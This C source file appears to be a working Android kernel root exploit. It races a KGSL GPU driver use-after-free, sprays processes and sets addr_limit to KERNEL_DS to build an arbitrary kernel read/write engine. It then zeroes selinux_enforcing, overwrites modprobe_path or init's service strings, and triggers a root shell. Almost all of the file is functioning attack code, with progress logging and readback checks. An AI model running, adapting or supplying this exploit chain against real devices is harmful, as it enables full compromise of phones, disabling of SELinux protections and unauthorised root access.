/*
 * KDP-safe route: no credential writes at all.
 *
 * The addr_limit primitive is turned into an arbitrary kernel read/write
 * engine: with addr_limit=KERNEL_DS this kernel builds every iovec as
 * ITER_KVEC, so read()/write() memcpy directly between a file and a kernel
 * virtual address.  The engine child never touches its own userspace
 * buffers (that is what oopses on PAN), only kernel addresses handed to it
 * through shared memory.
 *
 * Steps:
 *   1. KGSL race, pool release, 2000-child spray, small-batch scan.
 *   2. GPU-write addr_limit=KERNEL_DS to one found child; it becomes the
 *      kernel R/W service.
 *   3. Leak the child's saved kernel PC from thread.cpu_context, scan
 *      upward through the mapped image for "/sbin/modprobe".
 *   4. Dump the image prefix up to .data (for kallsyms if needed) and
 *      overwrite modprobe_path with the watcher script.
 *   5. Execute an unknown-format file, making the kernel run modprobe_path
 *      as root.  If SELinux blocks the helper, park and wait for
 *      /data/local/tmp/kaddr (selinux_enforcing and modprobe_path
 *      addresses parsed out of the dumped image), then clear enforcement
 *      and trigger again.
 */
#define main exploit_main
#include "main.c"
#undef main

#include "endgame.h"

/* The servant path lands in the slot that held "-socket-handoff" (15 bytes
 * including NUL), so it must be at most 14 characters.  /sdcard/rs is the
 * path the proven chain already uses; init runs /system/bin/sh on it, so the
 * noexec mount does not matter.  The app stages the script there. */
#define SERVANT_PATH "/sdcard/rs"

static int eg_kread_cb(uint64_t addr, void *out, size_t len);
static int eg_kwrite_cb(uint64_t addr, const void *in, size_t len);
static void eg_log_cb(const char *fmt, ...);

static int kp_fd = -1;
static int k_read_r = -1, k_write_w = -1;
static int g_idx = -1;
static uint64_t g_pc;
static uint64_t g_start;
static int g_dump_fd = -1;

static void kp(const char *fmt, ...) {
    char buf[256];
    va_list ap;
    va_start(ap, fmt);
    vsnprintf(buf, sizeof(buf), fmt, ap);
    va_end(ap);
    if (kp_fd < 0)
        kp_fd = open(KRW_DIR "/krw_progress",
                     O_WRONLY | O_CREAT | O_TRUNC, 0666);
    if (kp_fd >= 0) {
        (void)!write(kp_fd, buf, strlen(buf));
        fsync(kp_fd);
    }
    printf("[k] %s", buf);
    fflush(stdout);
}

static int kread(uint64_t addr, void *out, size_t len) {
    if (g_idx < 0) return -1;
    int rc = addr_limit_krw(g_idx, 1, addr, len);
    if (rc != (int)len) {
        kp("kread %llx len=%zu rc=%d\n", (unsigned long long)addr, len, rc);
        return -1;
    }
    if (lseek(k_read_r, 0, SEEK_SET) < 0) return -1;
    size_t got = 0;
    while (got < len) {
        ssize_t n = read(k_read_r, (char *)out + got, len - got);
        if (n <= 0) break;
        got += (size_t)n;
    }
    return got == len ? 0 : -1;
}

static int kwrite(uint64_t addr, const void *in, size_t len) {
    if (g_idx < 0) return -1;
    if (k_write_w < 0) return -1;
    if (lseek(k_write_w, 0, SEEK_SET) < 0) return -1;
    size_t put = 0;
    while (put < len) {
        ssize_t n = write(k_write_w, (const char *)in + put, len - put);
        if (n <= 0) return -1;
        put += (size_t)n;
    }
    if (ftruncate(k_write_w, (off_t)len) < 0) return -1;
    int rc = addr_limit_krw(g_idx, 2, addr, len);
    return rc == (int)len ? 0 : -1;
}

static void trigger_binfmt(void) {
    int fd = open(KRW_DIR "/trig", O_WRONLY | O_CREAT | O_TRUNC, 0777);
    if (fd >= 0) {
        static const unsigned char bad[4] = {0xff, 0xff, 0xff, 0xff};
        (void)!write(fd, bad, sizeof(bad));
        close(fd);
        (void)chmod(KRW_DIR "/trig", 0777);
    }
    pid_t p = fork();
    if (p == 0) {
        char *argv[] = { (char *)KRW_DIR "/trig", NULL };
        char *envp[] = { NULL };
        execve(argv[0], argv, envp);
        _exit(127);
    }
    /* Do not wait: request_module() waits for modprobe to exit, and the
     * watcher intentionally never exits. */
}

/* --- endgame glue ------------------------------------------------------ */
/* These run with the engine live, so they must not allocate, fork, or
 * write outside the logging path. */
static int eg_kread_cb(uint64_t addr, void *out, size_t len) {
    return kread(addr, out, len);
}
static int eg_kwrite_cb(uint64_t addr, const void *in, size_t len) {
    return kwrite(addr, in, len);
}
static void eg_log_cb(const char *fmt, ...) {
    char buf[256];
    va_list ap;
    va_start(ap, fmt);
    vsnprintf(buf, sizeof(buf), fmt, ap);
    va_end(ap);
    kp("%s", buf);
}

/* Publish the facts the app needs to drive patchinit.  patchinit talks to
 * the engine through /proc/<probe pid>/mem at the g_state array, so what it
 * needs is this process's own pid and the array's user-space address - not
 * the anchor child's pid or the KGSL alias.  Written atomically. */
static void publish_anchor(int idx, uint64_t state_base, uint64_t slide,
                           size_t elem) {
    char path[128], tmp[128];
    snprintf(path, sizeof(path), "%s/anchor", KRW_DIR);
    snprintf(tmp, sizeof(tmp), "%s/anchor.tmp", KRW_DIR);
    int fd = open(tmp, O_WRONLY | O_CREAT | O_TRUNC, 0666);
    if (fd < 0) return;
    char buf[192];
    int n = snprintf(buf, sizeof(buf),
                     "pid=%d\nidx=%d\nbase=%llx\nslide=%llx\nelem=%zu\n",
                     (int)getpid(), idx, (unsigned long long)state_base,
                     (unsigned long long)slide, elem);
    (void)!write(fd, buf, (size_t)n);
    fsync(fd);
    close(fd);
    (void)rename(tmp, path);
}

static int wait_root_id(int seconds) {
    for (int i = 0; i < seconds * 100; i++) {
        if (access(KRW_DIR "/root_id", F_OK) == 0) return 1;
        usleep(10000);
    }
    return 0;
}

static void show_root(void) {
    printf("[*] root_id:\n");
    (void)!system("/system/bin/cat /data/local/tmp/root_id 2>&1");
    (void)!system("echo 'id; getenforce' > /data/local/tmp/cmd2 2>/dev/null");
    sleep(2);
    printf("[*] root shell output:\n");
    (void)!system("/system/bin/cat /data/local/tmp/out2 2>&1");
}

int main(void) {
    setvbuf(stdout, NULL, _IONBF, 0);
    setvbuf(stderr, NULL, _IONBF, 0);
    g_start_ms = now_ms();
    if (guard_single_run() < 0) return 9;
    (void)unlink(KRW_DIR "/root_id");
    (void)unlink(KRW_DIR "/out2");
    (void)unlink(KRW_DIR "/cmd2");
    (void)unlink(KRW_DIR "/kaddr");
    g_target = target_profile_get();
    g_child_count = 2000;
    g_spray_batch = 200;
    g_pressure_bytes = 192UL * 1024 * 1024;
    g_mem_floor_kb = 500L * 1024;
    g_scan_batch_pages = 16;

    kp("start\n");
    if (addr_limit_prepare(g_target, g_child_count) < 0) {
        kp("prepare failed\n");
        return 2;
    }
    (void)addr_limit_krw_fds(&k_read_r, &k_write_w);
    kp("prepared kread=%d kwrite=%d\n", k_read_r, k_write_w);

    ctrls = mmap(NULL, sizeof(struct ctrl) * (size_t)g_child_count,
                 PROT_READ | PROT_WRITE, MAP_SHARED | MAP_ANONYMOUS, -1, 0);
    if (ctrls == MAP_FAILED) { kp("ctrls failed\n"); return 2; }
    memset(ctrls, 0, sizeof(struct ctrl) * (size_t)g_child_count);

    int fd = -1;
    uint64_t uaf = 0;
    for (int attempt = 0; attempt < 40; attempt++) {
        g_race_delay_us = 50 + (attempt % 15) * 25;
        if (race_once(&fd, &uaf) == 0) break;
        usleep(200000);
    }
    if (fd < 0) { kp("no race win\n"); return 1; }
    kp("race won gpu=%llx\n", (unsigned long long)uaf);

    drain_kgsl_pool();
    kp("pressure done\n");
    spray_children(fd);
    int alive = 0;
    for (int i = 0; i < g_child_count; i++)
        if (ctrls[i].pid > 0) alive++;
    (void)wait_children_ready(alive, 10000);
    kp("children ready=%d\n", alive);

    unsigned ctx = 0, ib_id = 0, dump_id = 0;
    uint64_t ib_gpu = 0, dump_gpu = 0;
    void *ib_vma = NULL, *dump_vma = NULL;
    if (kgsl_ctx(fd, &ctx) < 0) { kp("ctx failed\n"); return 3; }
    if (kgsl_alloc(fd, 0x400000, &ib_id, &ib_gpu, &ib_vma, 0) < 0) {
        kp("ib failed\n"); return 4;
    }
    if (kgsl_alloc(fd, KM_DUMP_BUFFER_SIZE, &dump_id, &dump_gpu,
                   &dump_vma, 0) < 0) {
        kp("dump alloc failed\n"); return 5;
    }
    struct found tasks[MAX_TASK_CANDIDATES];
    size_t count = 0;
    if (find_task_candidates(fd, ctx, ib_id, ib_gpu, ib_vma, 0x400000,
                             dump_id, dump_gpu, dump_vma, uaf, g_target,
                             tasks, MAX_TASK_CANDIDATES, &count) < 0 ||
        count == 0) {
        kp("scan failed count=%zu\n", count);
        return 6;
    }
    kp("scan n=%zu anchor pid=%d idx=%d base=%llx\n", count, tasks[0].pid,
       tasks[0].idx, (unsigned long long)tasks[0].page);

    /* The parked child's saved kernel PC is the safe starting point: it is
     * in .text, mapped and readable, and the image continues above it. */
    uint64_t base = tasks[0].page;
    if (base + g_target->task_cpu_context + 0x68 + 8 > uaf + UAF_SIZE) {
        kp("anchor cpu_context outside window\n");
        return 7;
    }
    uint32_t pcw[2] = {0};
    if (gpu_read_words(fd, ctx, ib_id, ib_gpu, ib_vma, 0x400000,
                       dump_id, dump_gpu, dump_vma,
                       base + g_target->task_cpu_context + 0x60,
                       pcw, 2) < 0) {
        kp("pc read failed\n");
        return 7;
    }
    g_pc = ((uint64_t)pcw[1] << 32) | pcw[0];
    kp("child pc=%llx\n", (unsigned long long)g_pc);
    if (g_pc < 0xffffffc010000000ULL || g_pc >= 0xfffffff800000000ULL) {
        kp("pc outside expected image range\n");
        return 7;
    }

    uint32_t kds[2] = {0xffffffffu, 0xffffffffu};
    if (gpu_write_words(fd, ctx, ib_id, ib_gpu, ib_vma, 0x400000,
                        base + g_target->task_addr_limit, kds, 2) < 0) {
        kp("addrlimit write failed\n");
        return 7;
    }
    uint32_t al[2] = {0};
    (void)gpu_read_words(fd, ctx, ib_id, ib_gpu, ib_vma, 0x400000,
                         dump_id, dump_gpu, dump_vma,
                         base + g_target->task_addr_limit, al, 2);
    kp("addrlimit=%08x%08x\n", al[1], al[0]);
    if (al[0] != 0xffffffffu || al[1] != 0xffffffffu) {
        kp("addrlimit readback mismatch; aborting\n");
        return 7;
    }

    g_idx = tasks[0].idx;
    addr_limit_krw_arm(g_idx);
    ctrls[g_idx].action = 1;
    __sync_synchronize();
    futex_wake_int(&ctrls[g_idx].action);
    kp("engine released idx=%d\n", g_idx);

    /* validate: read the page containing the saved PC */
    g_start = g_pc & ~0xfffULL;
    unsigned char *chunk = malloc(0x100000);
    if (!chunk) { kp("malloc failed\n"); return 8; }
    if (kread(g_start, chunk, 4096) < 0) {
        kp("engine validation failed\n");
        return 8;
    }
    kp("engine ok first=%02x %02x %02x %02x\n", chunk[0], chunk[1],
       chunk[2], chunk[3]);

    /*
     * Hand off to the in-process endgame.  It walks ->tasks for pid 0 and
     * pid 1, derives the KASLR slide from init_task->real_cred, clears
     * SELinux (kernel flag + userspace status page), rewrites init's own
     * service arguments, and fires ctl.start itself.
     *
     * Everything below runs with the engine live, so no path may return:
     * unwinding runs kgsl_release over the UAF'd entries and the SMMU page
     * tables take the SoC down.
     */
    {
        uint32_t gl[2] = {0};
        if (gpu_read_words(fd, ctx, ib_id, ib_gpu, ib_vma, 0x400000,
                           dump_id, dump_gpu, dump_vma,
                           base + g_target->task_group_leader, gl, 2) < 0) {
            kp("group_leader read failed; parking\n");
            for (;;) sleep(3600);
        }
        uint64_t self_task = ((uint64_t)gl[1] << 32) | gl[0];
        kp("self_task=%llx\n", (unsigned long long)self_task);

        struct endgame_io eg;
        eg.kread = eg_kread_cb;
        eg.kwrite = eg_kwrite_cb;
        eg.log = eg_log_cb;
        eg.self_task = self_task;

        /* endgame_run() derives the slide, clears SELinux and publishes
         * permissive to userspace, then returns the slide via eg.slide. */
        if (endgame_run(&eg, SERVANT_PATH) < 0) {
            kp("endgame failed; parking\n");
            for (;;) sleep(3600);
        }
        publish_anchor(tasks[0].idx, (uint64_t)(uintptr_t)addr_limit_state_base(),
                       eg_slide_out, addr_limit_state_elem());
        kp("anchor published slide=%llx\n", (unsigned long long)eg_slide_out);

        /* The proven patchinit rewrites init's service strings through this
         * engine; the app runs it and then fires ctl.start.  Park here so
         * the engine stays alive and the KGSL UAF is never unwound. */
        kp("engine parked for patchinit\n");
        for (;;) sleep(3600);
    }
    /*
     * Save the 4 KiB page containing the leaked child PC.  This page is
     * always mapped.  Matching its first bytes against the stock kernel
     * gives the exact KASLR shift for this boot; the runtime addresses of
     * selinux_enforcing and modprobe_path are their link-time addresses
     * plus that shift.  No risky large dumps are needed.
     */
    FILE *pf = fopen(KRW_DIR "/pcpage.bin", "wb");
    if (!pf) {
        kp("pcpage open failed\n");
        return 9;
    }
    if (fwrite(chunk, 1, 4096, pf) != 4096) {
        fclose(pf);
        kp("pcpage write failed\n");
        return 9;
    }
    fclose(pf);
    kp("pcpage saved g_start=%llx first=%02x %02x %02x %02x\n",
       (unsigned long long)g_start, chunk[0], chunk[1], chunk[2], chunk[3]);

    static const char path[] = KRW_DIR "/rs";

    /* Wait for addresses parsed from the dumped image.  The
     * engine and image stay valid as long as the device does not reboot. */
    kp("waiting for kaddr\n");
    for (int i = 0; i < 18000; i++) {   /* up to 15 min */
        if (access(KRW_DIR "/kaddr", F_OK) == 0) break;
        usleep(50000);
    }
    FILE *af = fopen(KRW_DIR "/kaddr", "r");
    if (!af) {
        kp("no kaddr; parking\n");
        for (;;) sleep(3600);
    }
    unsigned long long enforcing_addr = 0, modprobe_addr = 0;
    char line[256];
    while (fgets(line, sizeof(line), af)) {
        if (strstr(line, "enforcing")) {
            char *p = strchr(line, '=');
            if (p) enforcing_addr = strtoull(p + 1, NULL, 0);
        } else if (strstr(line, "modprobe")) {
            char *p = strchr(line, '=');
            if (p) modprobe_addr = strtoull(p + 1, NULL, 0);
        }
    }
    fclose(af);
    kp("kaddr enforcing=%llx modprobe=%llx\n", enforcing_addr,
       modprobe_addr);
    if (!enforcing_addr || !modprobe_addr) {
        kp("kaddr incomplete; parking\n");
        for (;;) sleep(3600);
    }
    if (kwrite(enforcing_addr, "\0\0\0\0", 4) < 0) {
        kp("enforcing write failed\n");
        return 11;
    }
    if (kwrite(modprobe_addr, path, sizeof(path)) < 0) {
        kp("modprobe write failed\n");
        return 11;
    }
    /* Read both back through the same engine before triggering. */
    memset(chunk, 0, 64);
    if (kread(enforcing_addr, chunk, 4) < 0 ||
        chunk[0] || chunk[1] || chunk[2] || chunk[3]) {
        kp("enforcing verify failed: %02x %02x %02x %02x\n",
           chunk[0], chunk[1], chunk[2], chunk[3]);
        return 12;
    }
    kp("enforcing verify ok\n");
    memset(chunk, 0, 64);
    if (kread(modprobe_addr, chunk, 32) < 0 ||
        memcmp(chunk, path, sizeof(path)) != 0) {
        kp("modprobe verify failed: %.32s\n", (char *)chunk);
        return 12;
    }
    kp("modprobe verify ok: %s\n", (char *)chunk);
    kp("enforcing cleared; retrigger\n");
    trigger_binfmt();
    int seen = wait_root_id(15);
    kp("trigger root_id=%d\n", seen);
    if (seen) {
        show_root();
        kp("root achieved after enforcing=0\n");
        sleep(30);
        return 0;
    }
    kp("failed; parking\n");
    for (;;) sleep(3600);
}
